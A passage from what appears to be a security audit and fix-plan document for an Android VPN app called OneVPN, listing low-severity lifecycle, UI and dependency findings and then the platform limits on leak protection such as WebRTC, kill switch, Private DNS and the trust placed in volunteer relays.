- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/ui/LocationsScreen.kt:158-171`, `MainViewModel.kt:123-191`
- **Fix Plan**: Support `sync(pingAfter = true)` so pull-to-refresh pings the newly synced server list instead of the stale one, and guard `connectFastest()` with a `quickConnectJob` so rapid taps do not run concurrent probes.
- **Status**: Planned (Phase 2)

#### L-05 — Minor Lifecycle/State Edge Cases (Service Adopt, Tile Launch, Stop Retry Timer)
- **Severity**: Low
- **Location**: `VpnController.kt:356-361`, `OneVpnTileService.kt:316-326`, `OpenVpnEngine.kt:232-238`
- **Fix Plan**: Restore `server` asynchronously when adopting a restarted `OpenVPNService`; pass `ACTION_QUICK_CONNECT` from `OneVpnTileService.openApp()`; track and cancel `stopFallback` Runnable in `OpenVpnEngine` with session check.
- **Status**: Planned (Phase 2)

#### L-06 — Deprecated Compose Indicator, Hardcoded Error Strings & OkHttp CVE Note
- **Severity**: Low
- **Location**: `SettingsSystem.kt:359`, `VpnController.kt`, `app/build.gradle.kts:115`
- **Fix Plan**:
  1. Update `LinearProgressIndicator(progress = { state.percent / 100f })` to eliminate deprecation warning.
  2. Localize user-facing error messages in `VpnController` into both `values/strings.xml` and `values-bn/strings.xml`.
  3. Note `okhttp:4.12.0` `CVE-2026-129482` (`CertificatePinner` trailing-dot hostname bypass): **not exploitable** in OneVPN because `CertificatePinner` is not used.
- **Status**: Planned (Phase 2)

---

## Platform & Network Limitations (Honest Boundaries)

1. **WebRTC**: Android's `VpnService` API cannot disable WebRTC inside third-party browsers. Full-tunnel IPv4 routing + IPv6 blocking + DNS leak protection prevents public IP/STUN leaks, but browsers may still expose local LAN candidates unless configured in the browser.
2. **App-Level Kill Switch vs System Always-on VPN**: An app-level `KillSwitchService` cannot prevent brief packet leaks during process death or if Android 12+ refuses background foreground-service start. Users who require zero-leak protection must enable Android **Settings -> Network & internet -> VPN -> OneVPN -> Always-on VPN + Block connections without VPN**.
3. **Android Private DNS (DoT)**: If the user configures Private DNS in Android system settings, Android routes DoT queries directly to that hostname (through the VPN tunnel when full-tunnel is active, or outside when bypassing). An app cannot override system Private DNS.
4. **Public Free VPN Trust Model**: VPNGate and scraped community relays are volunteer-operated exit nodes that see unencrypted egress traffic and use `ISRG Root X1` without `verify-x509-name`. Users should always rely on HTTPS/end-to-end encryption for sensitive traffic.
